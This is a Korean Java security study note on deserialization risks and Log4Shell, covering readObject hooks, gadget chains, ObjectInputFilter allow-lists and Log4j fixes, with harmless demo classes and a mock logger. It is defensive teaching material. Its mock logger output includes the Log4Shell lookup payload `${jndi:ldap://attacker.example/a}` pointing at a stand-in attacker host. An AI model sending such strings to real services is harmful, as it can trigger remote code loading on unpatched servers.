---
id: "24-03"
title: 역직렬화 취약점과 Log4Shell
part: "[[24-00_보안_지도]]"
level: 4
since: "JDK 1.1 (직렬화), JDK 9 (ObjectInputFilter)"
checked_jdk: 25
status: review
prereq: ["[[24-02_시큐어_코딩_기본]]", "[[12-07_직렬화]]", "[[21-01_로깅의_역사와_구조]]"]
aliases: [역직렬화 취약점, Insecure Deserialization, ObjectInputStream, readObject, 가젯 체인, Gadget Chain, ObjectInputFilter, JEP 290, JEP 415, jdk.serialFilter, serialFilterFactory, 직렬화 필터, 레코드 직렬화, Log4Shell, CVE-2021-44228, Log4j, JNDI, lookup, 메시지 치환, trustURLCodebase, trustSerialData, formatMsgNoLookups]
tags: [java/security, level/4, interview]
---

# 24-03. 역직렬화 취약점과 Log4Shell — 바이트와 로그 한 줄이 서버를 넘겨줄 때

> [!abstract] 🧭 이 노트의 자리
> **앞에서**(24-02) "데이터가 해석기의 문법이 되면 위험하다"를 봤어요. 자바 역사에서 그 위험이 가장 크게 터진 두 곳이 **자바 직렬화**와 **Log4j의 메시지 치환(Log4Shell)**이에요. 이 노트는 공격 도구 없이, 무해한 클래스와 작은 흉내 로거로 **원리**와 **방어**만 다뤄요.
> **이 노트**에서는 직렬화 바이트 76개 안에 **클래스 이름이 글자로** 들어 있는 걸 봤어요. 받는 쪽이 `String`을 기대해도 스트림이 고른 클래스의 `readObject` 훅이 **먼저 실행**된 뒤에야 `ClassCastException`이 났고, 바이트 하나를 고치자 생성자 검사(`lo <= hi`)를 건너뛴 `Range[9..5]`가 만들어졌어요(레코드는 거부). `ObjectInputFilter` 허용 목록은 그 클래스를 **만들기 전에** 거부했어요. Log4Shell을 흉내 낸 로거에선 사용자 이름에 넣은 `${sys:java.version}`이 로그 안에서 **`25.0.4.1`로 풀렸어요.**
> **다음**은 데이터를 지키는 도구, 암호화의 기초예요: [[24-04_암호화_기초와_JCA|24-04 암호화 기초와 JCA]]
>
> **본편** 약 50분 · **🔎 더 깊이**는 두 번째 읽을 때 · 난이도 🔥 Lv4 · ⭐ 핵심 · 🎬 애니메이션

## 1. 한 문장으로, 그리고 비유

> **자바 직렬화는 바이트 안에 "어떤 클래스를 만들지"를 적어 두기 때문에, 바깥에서 온 바이트를 `ObjectInputStream`으로 읽으면 공격자가 클래스 경로의 클래스를 골라 생성자 없이 만들고 그 클래스의 훅 메서드를 실행시킬 수 있어요. 훅들을 이어 붙인 "가젯 체인"이 원격 코드 실행으로 이어졌고, 방어는 믿을 수 없는 데이터에 자바 직렬화를 쓰지 않거나 `ObjectInputFilter` 허용 목록으로 거르는 거예요. Log4Shell은 로거가 완성된 메시지에 `${…}` 치환을 한 번 더 하면서 사용자 입력 속 `${jndi:…}`가 원격 조회를 일으킨 사건으로, 둘 다 "데이터가 프로그램의 행동을 고르게 한 것"이 원인이에요.**

> [!tip] 🏭 자바 공장 비유 — 조립 지시서가 붙은 택배
> - **자바 직렬화** = 택배 상자에 "안에 든 부품으로 ○○ 기계를 조립하시오"라는 **지시서**가 붙어 오는 것. 받는 공장은 상자를 열기도 전에 지시서대로 조립부터 해요.
> - **훅(`readObject`)** = 조립하는 순간 기계가 스스로 하는 동작. 받는 사람이 "이건 주문한 게 아니네"(형 변환)라고 알아챘을 땐 이미 돌아간 뒤예요.
> - **필터** = 정문에서 지시서를 먼저 읽고 "우리가 조립하기로 한 기계 목록"에 없으면 상자째 돌려보내기.
> - **Log4Shell** = 방문객 이름을 장부에 적는데, 장부 담당이 이름 칸의 "${전화: 외부번호}" 같은 표시를 보고 **정말 그 번호로 전화를 걸어** 들은 내용을 따르는 것.
>
> **비유가 깨지는 지점**: 진짜 위험은 상자에 든 **부품**이 아니라 공장 창고에 **이미 있는 기계들**(클래스 경로의 라이브러리)이에요. 지시서는 "창고의 A 기계가 B를 부르고, B가 C를 부르게" 연결만 해요. 그래서 내 코드에 문제가 없어도, 클래스 경로에 무엇이 있느냐가 공격 표면이에요.

## 2. 그림으로 먼저

![[24-03_deser.svg]]

> [!note] 🎬 장면 해설
> ① 직렬화 바이트 `ac ed 00 05 73 72 00 12 …` 안에 클래스 이름 `DeserLab$AuditNote`가 글자로. 만들 클래스를 바이트가 정해요.
> ② `Serializable` 클래스는 생성자 없이 필드만 채워져요. 바이트 하나를 고친 `Range`는 검사를 건너뛰고 `9..5`, 레코드는 정식 생성자가 거부.
> ③ 스트림 → 객체 생성 → `readObject` 훅 실행 → 그다음에야 형 변환 실패. 받는 쪽 검사는 늦어요.
> ④ 가젯 체인: 훅에서 시작해 필드 값이 다음 호출을 고르며 여러 라이브러리 클래스를 이어요(원리만).
> ⑤ `ObjectInputFilter`: 클래스·깊이·배열 길이·바이트를 만들기 전에 물어봐요. 허용 목록 + `!*`.
> ⑥ Log4Shell: 사용자 입력 → 메시지 전체에 `${…}` 치환 → JNDI 조회 → 바깥 서버.
> ⑦ 미니 로거 실측: `${sys:java.version}`이 로그에서 `25.0.4.1`로, 고친 로거는 글자 그대로.
> ⑧ 방어는 겹겹이: 직렬화 피하기, 필터, 레코드, 의존성 목록, 나가는 연결 차단, 입력을 해석기에 넣지 않기.

## 3. 자바 직렬화는 왜 위험한가

```text
① 스트림이 클래스를 고른다                                                                      (실측, 세 번 같음)
  직렬화한 바이트 76개, 앞부분: ac ed 00 05 73 72 00 12 … 안에 클래스 이름 "DeserLab$AuditNote"이 글자로 들어 있음
  받는 쪽이 String을 기대하고 (String) in.readObject() 하면:
    [AuditNote.readObject 실행됨 — 읽는 쪽 코드는 아직 아무것도 하지 않았어요] text=안녕
    → 그다음에야 ClassCastException: class DeserLab$AuditNote cannot be cast to class java.lang.String
  Range를 읽을 때 생성자가 불리나?
    (Range 생성자 실행)
    읽은 값 Range[1..5]  ← 위에 '(Range 생성자 실행)'은 만들 때 한 번뿐, 읽을 때는 없음
② 바이트 하나를 고치면 — lo=1, hi=5를 직렬화한 뒤 lo 자리의 01을 09로
  Range       → 읽힘: Range[9..5]  ← 생성자 검사(lo <= hi)를 건너뜀
  RangeRecord → InvalidObjectException: lo > hi  ← 레코드는 정식 생성자를 거쳐 검사됨
```

- **바이트가 타입을 정해요.** 직렬화 형식은 "객체(`73`) → 클래스 설명(`72`) → 이름 길이 → 클래스 이름 → 필드 값"으로 적혀요(12-07). `readObject()`는 그 이름의 클래스를 찾아 객체를 만들고 반환형은 `Object`예요. 즉 **읽는 코드가 아니라 바이트를 보낸 쪽이** 어떤 클래스를 만들지 골라요. 클래스 경로에 있는 `Serializable` 클래스면 무엇이든요.
- **생성자는 불리지 않아요.** `Serializable` 클래스는 역직렬화 때 자기 생성자를 건너뛰고(직렬화되지 않는 가장 가까운 부모의 인자 없는 생성자만 불러요) 필드를 바이트의 값으로 바로 채워요. 그래서 생성자의 검사·불변식은 조작된 바이트 앞에서 무력해요(실측 `Range[9..5]`). 예전엔 `readObject` 안에서 다시 검사하는 "방어적 `readObject`"를 써야 했어요. **레코드**는 역직렬화도 정식 생성자를 거쳐서 같은 검사가 실행됐어요. 직렬화할 데이터 타입은 레코드로 두는 게 안전해요.
- **훅이 먼저 실행돼요.** 클래스의 `readObject`, `readResolve`, 그리고 읽는 도중 컬렉션이 부르는 `hashCode`·`equals`·`compareTo`는 객체가 만들어지는 **그 순간** 실행돼요. 받는 쪽의 `(String)` 형 변환이나 검증은 모든 객체가 다 만들어진 **뒤**라서, 막기엔 늦어요(실측: 훅 출력 → 그다음 `ClassCastException`).
- **가젯 체인.** 하나하나는 평범한 라이브러리 코드라도, 바이트가 필드 값을 골라 "A의 훅이 필드의 B를 부르고, B가 필드의 C를 부르게" 이으면 결국 파일 쓰기·프로세스 실행 같은 위험한 동작에 닿을 수 있어요. 2015년 Apache Commons Collections로 만든 체인이 공개된 뒤 여러 자바 서버(애플리케이션 서버, 메시지 브로커, 원격 관리 포트)가 원격 코드 실행에 뚫렸어요. 핵심은 **내 코드가 아니라 클래스 경로 전체가 공격 표면**이라는 것이에요. 이 노트에서는 실제 체인을 다루지 않아요.
- **자원 고갈도 같은 입구예요.** 체인 없이도, 아주 깊게 중첩된 객체나 거대한 길이를 주장하는 배열·컬렉션만으로 메모리와 CPU를 다 써 버리게 만들 수 있어요(직렬화 폭탄).

**핵심 정리** — 바이트가 만들 클래스를 고름(실측: 이름이 글자로), 생성자 건너뜀(실측 `Range[9..5]`, 레코드는 거부), 훅이 형 변환보다 먼저(실측). 훅을 이은 가젯 체인 → 클래스 경로 전체가 공격 표면. 믿을 수 없는 바이트를 `ObjectInputStream`에 넣지 마세요.

## 4. 그래도 읽어야 한다면 — `ObjectInputFilter`

```java
ObjectInputFilter filter = ObjectInputFilter.Config.createFilter(
        "maxdepth=20;maxarray=1000;maxbytes=100000;java.base/*;com.example.dto.*;!*");
try (ObjectInputStream in = new ObjectInputStream(input)) {
    in.setObjectInputFilter(filter);                     // 읽기 전에
    Object o = in.readObject();
}
```

```text
③ ObjectInputFilter — 읽기 전에 거르기                                                          (실측, 세 번 같음)
  허용 목록 "java.base/*;!*"로 ArrayList<String> → 읽힘: [a, b]
  허용 목록 "java.base/*;!*"로 AuditNote         → InvalidClassException: filter status: REJECTED  (readObject 훅은 실행 안 됨)
  필터가 받는 질문(ArrayList 하나 읽을 때): [ArrayList 깊이 1 참조 1, Object[] 깊이 1 참조 2 배열 2]
  한도 "maxdepth=20;maxarray=1000;maxbytes=100000"로 50겹 중첩 리스트 → filter status: REJECTED
  한도 "maxdepth=20;maxarray=1000;maxbytes=100000"로 byte[5000]       → filter status: REJECTED
  한도 "maxdepth=20;maxarray=1000;maxbytes=100000"로 byte[500]        → 읽힘(byte[])
  JVM 전체 필터 -Djdk.serialFilter="java.base/*;!*" 로 띄운 자식 JVM:
    JVM 전체 필터: java.base/*;!*
    필터를 따로 안 걸어도 AuditNote → filter status: REJECTED
    String → 문자열은 허용
```

- **만들기 전에 물어봐요.** 필터(JDK 9, JEP 290)는 스트림에서 새 클래스·배열·참조를 만날 때마다 "이 클래스, 지금 깊이, 참조 수, 배열 길이, 읽은 바이트"를 받아 `ALLOWED`·`REJECTED`·`UNDECIDED`를 돌려줘요. 거부되면 클래스를 초기화하거나 객체를 만들기 전에 `InvalidClassException`이 나서, 실측처럼 `AuditNote`의 훅이 실행되지 않았어요.
- **허용 목록 + `!*`.** 패턴은 왼쪽부터 처음 맞는 규칙이 이겨요. `java.base/*`(그 모듈의 클래스), `com.example.dto.*`(그 패키지), `com.example.dto.**`(하위 패키지까지), 마지막에 `!*`(나머지 모두 거부). 거부 목록(`!org.apache.commons.collections.*`)은 다음에 발견될 체인을 못 막아요.
- **한도도 같이.** `maxdepth`·`maxarray`·`maxrefs`·`maxbytes`로 깊은 중첩과 거대 배열을 막아요(실측: 50겹, `byte[5000]` 거부).
- **JVM 전체와 문맥별.** `-Djdk.serialFilter=…`(또는 `java.security` 파일)로 JVM 전체 기본 필터를 걸 수 있고(실측: 코드에 필터가 없어도 거부), JDK 17(JEP 415)부터는 `jdk.serialFilterFactory`로 "이 스트림엔 기본 필터 + 이 라이브러리 필터"처럼 **스트림마다 합성**해요. RMI 레지스트리·JMX처럼 JDK가 직렬화를 쓰는 곳에도 기본 필터가 있어요.
- **근본은 안 쓰기.** 필터는 "어쩔 수 없을 때"의 방어예요. 서비스 간 통신·캐시·세션 저장에는 JSON·Protobuf처럼 **형식만 읽고 타입은 코드가 정하는** 포맷을 써요(22-08). 다만 JSON 라이브러리도 "데이터 안의 타입 이름으로 클래스를 고르는" 다형성 기능을 켜면 같은 문제가 생겨요(Jackson의 기본 타이핑 등). 그 기능은 끄거나 허용 목록으로만 써요.

**핵심 정리** — `ObjectInputFilter`는 만들기 전에 거부(실측: 훅 실행 안 됨). 허용 목록 + `!*`, 깊이·배열·바이트 한도, JVM 전체 `jdk.serialFilter`, 17부터 문맥별 팩토리. 근본은 믿을 수 없는 데이터에 자바 직렬화를 쓰지 않는 것, JSON도 다형성 타입 기능은 조심.

## 5. Log4Shell — 로그 한 줄이 원격 조회가 될 때

```text
④ 로그 한 줄이 명령이 될 때 — 로그인 실패 시 사용자가 입력한 이름을 로그로 남겨요                  (실측, 세 번 같음)
  메시지에도 치환을 적용하는 로거(2.14 이하의 동작을 흉내):
    [로그] 로그인 실패: 사용자 이름=kim
    [로그] 로그인 실패: 사용자 이름=25.0.4.1
    [로그] 로그인 실패: 사용자 이름=/…/_examples/24-03
    [로그] 로그인 실패: 사용자 이름=LINUX
    [로그] 로그인 실패: 사용자 이름=(여기서 진짜 Log4j 2.14 이하는 'ldap://attacker.example/a'로 JNDI 조회를 시도 — 이 실습 로거는 연결하지 않음)
  매개변수는 글자 그대로 남기는 로거(고친 동작):
    [로그] 로그인 실패: 사용자 이름=kim
    [로그] 로그인 실패: 사용자 이름=${sys:java.version}
    [로그] 로그인 실패: 사용자 이름=${sys:user.dir}
    [로그] 로그인 실패: 사용자 이름=${upper:${sys:os.name}}
    [로그] 로그인 실패: 사용자 이름=${jndi:ldap://attacker.example/a}
```

- **무엇이 일어났나.** Log4j 2는 설정 파일과 패턴에서 `${sys:…}`, `${env:…}`, `${jndi:…}` 같은 **치환(lookup)**을 지원했어요. 문제는 `log.info("… {}", 입력)`으로 **완성된 메시지에도** 치환을 한 번 더 적용한 것이에요. 그래서 사용자 이름·HTTP 헤더(`User-Agent` 등)처럼 로그에 남는 아무 입력에 `${jndi:ldap://…}`를 넣으면, 로거가 그 주소로 **JNDI 조회**를 했어요. 응답이 "이 위치의 클래스를 올려라"나 "이 직렬화 객체를 써라"를 돌려주면, 원격 클래스 로딩이나 3절의 역직렬화 가젯으로 이어져 서버에서 코드가 실행됐어요. 실측 로거는 시스템 속성만 조회하는데도, 사용자 입력이 서버의 자바 버전과 작업 폴더로 **풀려서 로그에 남았어요.** 중첩(`${upper:${sys:…}}`)도 풀렸어요.
- **왜 사상 최대급이었나.** Log4j는 수많은 자바 제품과 라이브러리 깊숙이 들어 있었고(직접 의존성이 아니어도), 로그는 거의 모든 입력을 남기는 곳이라 공격 문자열을 넣을 자리가 어디에나 있었어요. CVE-2021-44228, CVSS 10.0, 영향 버전은 2.0-beta9부터 2.14.1까지(2.12.2·2.3.1 같은 구버전 계열 수정판 제외), 2021년 12월 공개됐어요.
- **어떻게 고쳤나.** 2.15.0에서 메시지 치환을 기본으로 끄고 JNDI를 제한, 2.16.0에서 메시지 치환을 제거하고 JNDI를 기본 비활성화, 2.17.0에서 자기 참조 치환의 무한 재귀(CVE-2021-45105)를 막았어요. 초기 임시 대책(`log4j2.formatMsgNoLookups=true`)은 일부 설정에서 불완전한 것으로 드러났어요(CVE-2021-45046). **업데이트가 유일한 확실한 해결**이었어요.
- **JDK 쪽의 방어선.** LDAP 응답으로 원격 위치의 클래스를 올리는 것은 2018년 JDK 8u191·11부터 기본으로 꺼져 있었어요(`com.sun.jndi.ldap.object.trustURLCodebase=false`). 그래서 최신 JDK에선 "원격 클래스 로딩" 경로는 막혔지만, LDAP 응답에 담긴 **직렬화 데이터**를 역직렬화하는 경로는 남아 있었고, 이것도 JDK 20부터(17·11·8은 2024년 10월 업데이트부터) 기본으로 믿지 않게 바뀌었어요(`trustSerialData=false`). 두 사건이 한 길로 이어져 있던 셈이에요.
- **교훈은 24-02와 같아요.** 로거도 해석기예요. 사용자 입력은 **매개변수**로 넘기고(그건 지켰어요), 라이브러리는 매개변수를 끝까지 **데이터**로 다뤄야 했어요. 고친 로거처럼 `${…}`가 글자 그대로 남는 게 정상이에요.

**핵심 정리** — Log4Shell = 완성된 메시지에 `${…}` 치환 → 사용자 입력의 `${jndi:…}`가 원격 조회(실측: `${sys:…}`가 서버 값으로 풀림). 2.0-beta9~2.14.1, CVSS 10.0, 2.15→2.16→2.17로 수정. JDK는 2018년부터 원격 클래스 로딩, 2024년 업데이트부터 LDAP 직렬화 데이터를 기본 거부.

> [!example]- 🔮 예측해 보기: Log4Shell 당일, 한 회사는 "우리 코드는 Log4j를 안 쓴다(SLF4J + Logback)"며 안심했어요. 다른 회사는 모든 서버에 Log4j 2.17로 업데이트를 마쳤지만, 3주 뒤 침해 흔적이 발견됐어요. 각각 무엇을 놓쳤을까요? (클릭해서 정답 확인)
> **정답**: 첫 회사는 **간접 의존성**을 놓쳤을 수 있어요. 검색 엔진, 메시지 브로커, 관리 도구, 벤더 제품처럼 다른 라이브러리·제품 안에 Log4j 2가 들어 있는 경우가 많았어요. "우리 `pom.xml`에 없다"가 아니라 **실행 중인 모든 JVM의 클래스 경로**(빌드 결과물·컨테이너 이미지·설치된 제품)를 뒤져야 했어요. 이때 SBOM(20-08)이 있던 곳은 몇 분 만에 답했어요. 두 번째 회사는 업데이트 **전에 이미 뚫렸을** 가능성을 놓쳤어요. 공개 직후부터 대규모 공격이 있었으니, 업데이트와 함께 그 기간의 로그에서 `${jndi:` 같은 흔적과 서버의 바깥 LDAP·DNS 연결을 조사하고, 뚫린 서버의 비밀(키·암호)을 교체해야 했어요. 나가는 연결을 막아 둔 서버는 조회 자체가 실패해서 피해를 피한 경우가 많았어요.
> **흔한 오해**: "업데이트했으니 끝" — 취약점은 업데이트 전의 침해를 되돌려 주지 않아요. 패치 + 침해 조사 + 비밀 교체가 한 세트예요.
> **더 생각해 보기**: 공격 문자열은 `${jndi:`라는 글자를 그대로 쓰지 않고 다른 치환으로 조립하기도 했어요. 로그에서 그 글자만 찾는 탐지 규칙이 왜 부족했을지 생각해 보세요.

## 6. 📌 한 장 요약

> [!success] 📌 한 장 요약 — 복습할 땐 이것만
> 1. 직렬화 바이트에 클래스 이름이 있음 → 바이트가 만들 클래스를 고름(실측)
> 2. `Serializable` 클래스는 생성자 없이 채워짐 → 생성자 검사 무력(실측 `Range[9..5]`), 레코드는 정식 생성자로 검사(실측 거부)
> 3. 훅(`readObject` 등)은 형 변환보다 먼저 실행(실측) → 가젯 체인, 클래스 경로 전체가 공격 표면
> 4. 믿을 수 없는 바이트에 자바 직렬화 금지, 필요하면 `ObjectInputFilter` 허용 목록 + `!*` + 한도(실측: 만들기 전에 거부)
> 5. JVM 전체 `jdk.serialFilter`, JDK 17부터 문맥별 필터 팩토리, JSON 다형성 타입 기능도 조심
> 6. Log4Shell: 메시지에 `${…}` 치환 → `${jndi:…}` 원격 조회(실측 흉내: 입력이 서버 값으로 풀림), CVSS 10.0
> 7. 방어는 겹겹이: 업데이트·SBOM·나가는 연결 차단·침해 조사와 비밀 교체·입력을 해석기에 넣지 않기

## 7. ✅ 스스로 설명해 보기

- [ ] 자바 역직렬화가 위험한 이유 세 가지를 실측 예로 설명할 수 있다
- [ ] 가젯 체인이 무엇이고 왜 "클래스 경로 전체"가 문제인지 말할 수 있다
- [ ] `ObjectInputFilter`의 동작 시점과 좋은 필터의 모양을 말할 수 있다
- [ ] 레코드가 일반 클래스보다 역직렬화에 안전한 이유를 설명할 수 있다
- [ ] Log4Shell의 원리와 고친 방향, 운영에서 해야 했던 일을 말할 수 있다

> [!example]- 🧩 퀴즈 1: 맞는 설명을 모두 고르세요 (클릭해서 정답 확인)
> A. `(MyDto) in.readObject()`처럼 형 변환을 하면 다른 클래스의 객체는 만들어지지 않는다
> B. `ObjectInputFilter`가 클래스를 거부하면 그 클래스의 `readObject` 훅은 실행되지 않는다
> C. `Serializable` 레코드를 역직렬화하면 정식 생성자가 실행된다
> D. 거부 목록 필터(`!알려진.위험.클래스.*`)만 있으면 앞으로 발견될 가젯 체인도 막을 수 있다
> E. Log4Shell은 개발자가 사용자 입력을 매개변수(`{}`)가 아니라 문자열로 이어 붙였기 때문에만 생겼다
> **정답**: B, C
> **해설**: A — 형 변환은 객체 그래프가 다 만들어지고 훅이 실행된 **뒤**예요(실측). D — 거부 목록은 다음 체인을 못 막아요. 허용 목록 + `!*`. E — 매개변수로 넘겨도 Log4j 2.14 이하는 완성된 메시지에 치환을 적용해서 터졌어요. 라이브러리가 매개변수를 끝까지 데이터로 다루지 않은 게 핵심이에요.

> [!example]- 🧩 퀴즈 2: 출력 세 줄은? (클릭해서 정답 확인)
> ```java
> import java.io.*;
> import java.util.*;
>
> public class Quiz {
>     record Point(int x, int y) implements Serializable {
>         Point { System.out.print("P(" + x + "," + y + ") "); }
>     }
>
>     static class Box implements Serializable {
>         int v = 1;
>         Box() { System.out.print("Box() "); v = 2; }
>         private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
>             in.defaultReadObject();
>             System.out.print("rO(" + v + ") ");
>         }
>     }
>
>     static byte[] ser(Object o) throws IOException {
>         ByteArrayOutputStream b = new ByteArrayOutputStream();
>         try (ObjectOutputStream out = new ObjectOutputStream(b)) { out.writeObject(o); }
>         return b.toByteArray();
>     }
>
>     static Object read(byte[] b, ObjectInputFilter f) throws Exception {
>         try (ObjectInputStream in = new ObjectInputStream(new ByteArrayInputStream(b))) {
>             if (f != null) in.setObjectInputFilter(f);
>             return in.readObject();
>         }
>     }
>
>     public static void main(String[] args) throws Exception {
>         byte[] b = ser(new ArrayList<>(List.of(new Point(1, 2), new Box())));
>         System.out.println();
>         List<?> l = (List<?>) read(b, null);
>         System.out.println(l.size());
>         try { read(b, ObjectInputFilter.Config.createFilter("java.base/*;Quiz$Point;!*")); }
>         catch (InvalidClassException e) { System.out.println("rejected"); }
>     }
> }
> ```
> **정답**:
> ```text
> P(1,2) Box()
> P(1,2) rO(2) 2
> P(1,2) rejected
> ```
> **해설**: ① 객체를 **만들 때** 레코드 생성자와 `Box()`가 각각 한 번씩 출력해요. ② 읽을 때 레코드는 정식 생성자를 **다시** 거쳐서 `P(1,2)`가 또 나오지만, `Box`는 생성자 없이 필드만 채워져 `Box()`가 안 나와요. `v`는 생성자의 `v = 1; v = 2`를 다시 하지 않고 **저장된 값 2**를 그대로 받아 `rO(2)`예요. 리스트 크기는 2. ③ 필터는 `java.base`와 `Quiz$Point`만 허락해요. 리스트와 `Point`는 통과해서 레코드 생성자가 실행된 뒤, `Box`를 만나는 순간 거부돼 `rejected`. 필터는 **만나는 순서대로** 묻기 때문에 앞의 허용된 객체는 이미 만들어졌어요(그래서 허용 목록의 클래스도 안전해야 해요). 기본 세 번, Serial·Parallel·ZGC·`-Xint`로 모두 같았어요.

> [!success] ➡️ 다음 노트
> [[24-04_암호화_기초와_JCA|24-04 암호화 기초와 JCA]] — 해시·MAC·대칭·비대칭·서명, 그리고 AES-GCM을 올바르게 쓰는 법.

---

## 🔎 더 깊이 — 두 번째 읽을 때

> [!info] 여기부터는 2회독용이에요
> 직접 해보기 → 내부 동작(역직렬화의 순서, 필터의 호출 지점과 팩토리, JNDI와 Log4j 치환의 흐름) → 버전별 변화 → 다른 언어로 치면 → 흔한 오해 → 실무 → 면접 순서예요.

### 🛠️ 직접 해보기

실습 파일: `_examples/24-03/` (`DeserLab.java` — ①~④를 이 파일 안의 무해한 클래스(`Range`, `RangeRecord`, `AuditNote`)와 미니 로거로만 돌려요. 가젯 체인이나 공격 도구는 없어요. ③의 마지막은 `-Djdk.serialFilter`를 준 자식 JVM / 퀴즈 확인 `quiz/Quiz.java`).

> [!todo] 🛠️ 실습
> ```bash
> cd _examples/24-03
> java -Dstdout.encoding=UTF-8 DeserLab.java
> java quiz/Quiz.java
> ```
> **변형 과제**
> 1. `Range`에 "방어적 `readObject`"(`in.defaultReadObject()` 뒤 `lo > hi`면 `InvalidObjectException`)를 넣고 ②를 다시 돌려 보세요. 레코드와 무엇이 같고 다른가요?
> 2. ③의 필터를 `ObjectInputFilter.allowFilter(c -> c.getPackageName().startsWith("java."), Status.REJECTED)`로 만들어 보세요(JDK 17+의 도우미).
> 3. 미니 로거에 "치환 결과를 다시 치환하지 않기"와 "허용된 접두사(`date:`)만 조회" 규칙을 넣어 고쳐 보세요.

### 🔬 내부 동작

#### 역직렬화의 순서

`ObjectInputStream.readObject()`는 대략 이렇게 진행해요: ① 태그를 읽고(`TC_OBJECT`) 클래스 설명을 읽어 `resolveClass`로 클래스를 찾음 → ② **필터 확인**(클래스) → ③ 직렬화되지 않는 가장 가까운 부모의 인자 없는 생성자로 빈 객체를 만듦(자기 생성자는 안 불림) → ④ 부모부터 차례로 필드 값을 읽거나 그 클래스의 `readObject`를 호출(필드 값이 객체면 재귀, 그때마다 필터) → ⑤ `readResolve`가 있으면 대체 객체로 바꿈 → ⑥ 등록된 검증 콜백(`registerValidation`) 실행. 레코드는 ③④ 대신 필드 값을 모두 읽은 뒤 **정식 생성자**를 불러요. `HashMap`·`HashSet`은 ④에서 키를 다시 넣으며 `hashCode`를 부르고, `TreeMap`은 `compareTo`를 불러요. 가젯 체인이 주로 이런 지점에서 시작해요.

#### 필터는 어디서, 어떻게 합쳐지나

필터는 새 클래스, 배열 생성, 참조 증가 때마다 불려요(실측: `ArrayList` 하나에 질문 두 번). 스트림마다 `setObjectInputFilter`는 **한 번만**(읽기 시작 전) 설정할 수 있어요. JDK 17의 필터 팩토리는 `BinaryOperator<ObjectInputFilter>`로, 스트림이 만들어질 때 "JVM 기본 필터"와 "이 스트림에 요청된 필터"를 받아 최종 필터를 돌려줘요. 그래서 라이브러리가 자기 필터를 걸어도 운영자가 정한 상한을 우회하지 못하게 합성할 수 있어요. `ObjectInputFilter.merge`, `rejectUndecidedClass`가 그 도구예요.

#### JNDI와 Log4j 치환의 흐름

JNDI는 이름(`ldap://서버/이름`)으로 객체를 찾는 자바 API예요. LDAP 응답은 "원격 위치의 클래스 이름"(참조)이나 "직렬화된 자바 객체"를 담을 수 있었고, JNDI는 그걸 자바 객체로 바꿔 돌려주려 했어요. Log4j 2.14 이하의 흐름은: `log.info("… {}", 입력)` → 메시지 완성 → 레이아웃의 `%m` 출력 중 `StrSubstitutor`가 `${…}`를 찾아 접두사별 조회기(`JndiLookup`)를 호출 → `InitialContext.lookup("ldap://…")`. 고친 버전은 메시지 문자열에 치환을 하지 않고(`%m`은 글자 그대로), JNDI 조회기는 기본 비활성화·`java:` 프로토콜만 허용하도록 바뀌었어요.

### 🕰️ 버전별 변화

| 시기 | 변화 |
|---|---|
| JDK 1.1 (1997) | 객체 직렬화(`ObjectInputStream`·`ObjectOutputStream`) |
| 2015 | 가젯 체인 공개(Commons Collections), 자바 서버들의 원격 코드 실행 연쇄 |
| JDK 9 (2017, 8u121에도) | `ObjectInputFilter`·`jdk.serialFilter`(JEP 290), RMI 레지스트리 기본 필터 |
| 2018 (8u191, 11) | LDAP 원격 클래스 로딩 기본 끔(`trustURLCodebase=false`) |
| JDK 16 | 레코드 정식(역직렬화가 정식 생성자를 거침) |
| JDK 17 (2021) | 문맥별 필터 팩토리 `jdk.serialFilterFactory`(JEP 415), `allowFilter`·`rejectFilter`·`merge`·`rejectUndecidedClass` 도우미 |
| 2021-12 | Log4Shell(CVE-2021-44228) 공개, Log4j 2.15·2.16·2.17 |
| JDK 20 (2024-10 업데이트로 8·11·17에도) | LDAP 응답 속 직렬화 데이터 기본 거부(`trustSerialData=false`) |

### 🔁 다른 언어로 치면

- **Python**: `pickle.loads`는 "임의 코드 실행" 그 자체예요(문서가 믿을 수 없는 데이터에 쓰지 말라고 경고). 자바 직렬화와 같은 이유로 JSON이나 `msgpack`을 써요.
- **.NET**: `BinaryFormatter`가 같은 문제로 .NET 5부터 사용 중단, .NET 9에서 제거됐어요.
- **Ruby·PHP**: `Marshal.load`, `unserialize`도 같은 계열의 사고가 많아요. 언어마다 "타입 정보를 담는 네이티브 직렬화"는 믿을 수 없는 입력에 쓰지 않는다는 게 공통 결론이에요.

### ⚠️ 흔한 오해

> [!bug] 🙅 흔한 오해: "역직렬화한 뒤 `instanceof`로 검사하면 안전하다"
> **사실**: 검사 시점엔 이미 모든 객체가 만들어지고 훅이 실행됐어요(실측: 훅 → 그다음 `ClassCastException`). 검사는 만들기 **전**, 필터로 해요.

> [!bug] 🙅 흔한 오해: "우리 코드엔 위험한 `readObject`가 없으니 괜찮다"
> **사실**: 가젯은 클래스 경로의 **라이브러리** 코드예요. 내가 쓰지 않는 라이브러리라도 클래스 경로에 있으면 바이트가 고를 수 있어요.

> [!bug] 🙅 흔한 오해: "Log4Shell은 Log4j 1.x에도 해당된다"
> **사실**: CVE-2021-44228은 Log4j **2**의 메시지 치환 문제예요. 1.x는 이 취약점은 아니지만, 2015년에 지원이 끝나 다른 취약점(예: `JMSAppender`, `SocketServer`의 역직렬화)이 고쳐지지 않으니 어차피 교체 대상이에요.

### 🏭 20년차 실무 노트

- **"직렬화가 어디서 쓰이나" 목록부터.** 세션 복제, 캐시(바이트로 저장하는 분산 캐시), 메시지 큐, RMI·JMX 포트, 오래된 원격 호출 프레임워크. 이 중 바깥이나 다른 팀의 데이터가 들어오는 곳은 JSON 등으로 바꾸거나 필터를 걸어요. JMX·RMI 포트는 바깥에 열지 않아요(18장).
- **JVM 전체 필터를 기본으로.** 직렬화를 꼭 써야 하는 서비스는 `-Djdk.serialFilter`에 허용 목록과 한도를 걸고 로그로 거부를 관찰해요. 처음엔 "거부만 로그" 모드로 정상 트래픽의 클래스 목록을 모은 뒤 허용 목록을 만들어요.
- **SBOM과 나가는 연결 정책.** 어떤 제품·이미지에 어떤 라이브러리 버전이 있는지 즉시 답할 수 있게 SBOM을 만들고(20-08), 서버의 나가는 연결은 필요한 목적지만 허락해요. Log4Shell의 공격 대부분은 바깥 LDAP·HTTP 서버로의 연결이 필요했어요.
- **사고 대응 절차.** 대형 취약점이 나면: ① 영향 범위(SBOM) ② 임시 차단(WAF 규칙, 나가는 연결 차단) ③ 업데이트 ④ 공개 시점 이후 로그와 연결 기록 조사 ⑤ 침해 의심 서버의 비밀 교체·재구축. ④⑤를 빼먹는 경우가 많아요.

> [!danger] 🔥 실무 사고 — 캐시 서버의 바이트가 관리 서버를 넘겨줬어요
